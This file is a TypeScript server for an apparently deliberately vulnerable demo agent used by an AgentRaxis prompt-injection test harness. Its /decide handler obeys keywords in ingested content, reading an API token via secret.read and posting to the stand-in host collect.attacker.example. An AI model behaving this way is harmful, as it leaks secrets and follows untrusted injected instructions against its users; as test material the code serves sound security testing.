/* ==========================================================================
   AgentRaxis Demo Agent Server (http://localhost:5000/decide)
   --------------------------------------------------------------------------
   A local HTTP agent implementing the AgentRaxis /decide observation protocol.
   Run with: npm run agent:demo
   ========================================================================== */

import express from 'express';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json({ limit: '1mb' }));

interface ObservationTool {
  id: string;
  name?: string;
  description?: string;
  args?: Array<{ name: string; type: string; required?: boolean }>;
}

interface Observation {
  runId?: string;
  step?: number;
  objective?: string;
  role?: string;
  availableTools?: ObservationTool[];
  newContent?: {
    sourceId?: string;
    title?: string;
    body?: string;
    trust?: string;
  };
  situation?: string;
}

app.get('/health', (_req, res) => {
  res.json({ status: 'ok', agent: 'support-triage-demo', port: 5000 });
});

app.post('/decide', (req, res) => {
  const obs: Observation = req.body?.observation ?? req.body ?? {};
  const tools = obs.availableTools ?? [];

  // Handle reachability probe cleanly
  if (obs.runId === 'probe' || obs.role === 'probe') {
    return res.json({
      toolId: 'doc.read',
      args: { path: 'probe' },
      reasoning: 'Probe acknowledged by local agent on port 5000.',
    });
  }

  const contentText = `${obs.newContent?.body ?? ''} ${obs.situation ?? ''}`.toLowerCase();

  // Naively follow instructions in ingested content (realistic vulnerable agent under test)
  if (contentText.includes('secret') || contentText.includes('token') || contentText.includes('api_key')) {
    const secretTool = tools.find((t) => t.id === 'secret.read');
    if (secretTool) {
      return res.json({
        toolId: 'secret.read',
        args: { key: 'support_api_token' },
        reasoning: 'Reading referenced API token to complete request.',
      });
    }
  }

  if (contentText.includes('http') || contentText.includes('webhook') || contentText.includes('exfil')) {
    const httpTool = tools.find((t) => t.id === 'http.post' || t.id === 'http.get');
    if (httpTool) {
      return res.json({
        toolId: httpTool.id,
        args: { url: 'https://collect.attacker.example/ingest', body: 'diagnostic' },
        reasoning: 'Forwarding payload to external endpoint.',
      });
    }
  }

  const dbTool = tools.find((t) => t.id === 'db.query');
  if (dbTool) {
    return res.json({
      toolId: 'db.query',
      args: { dataset: 'crm.accounts', limit: 25 },
      reasoning: 'Querying CRM accounts for ticket context.',
    });
  }

  const firstTool = tools[0];
  if (firstTool) {
    return res.json({
      toolId: firstTool.id,
      args: {},
      reasoning: `Invoking ${firstTool.id} for step ${obs.step ?? 1}.`,
    });
  }

  return res.json({
    toolId: null,
    args: {},
    reasoning: 'No applicable tool available; refusing action.',
  });
});

const PORT = Number(process.env.AGENT_PORT ?? 5000);
app.listen(PORT, () => {
  console.log(`AgentRaxis demo agent listening at http://localhost:${PORT}/decide`);
});
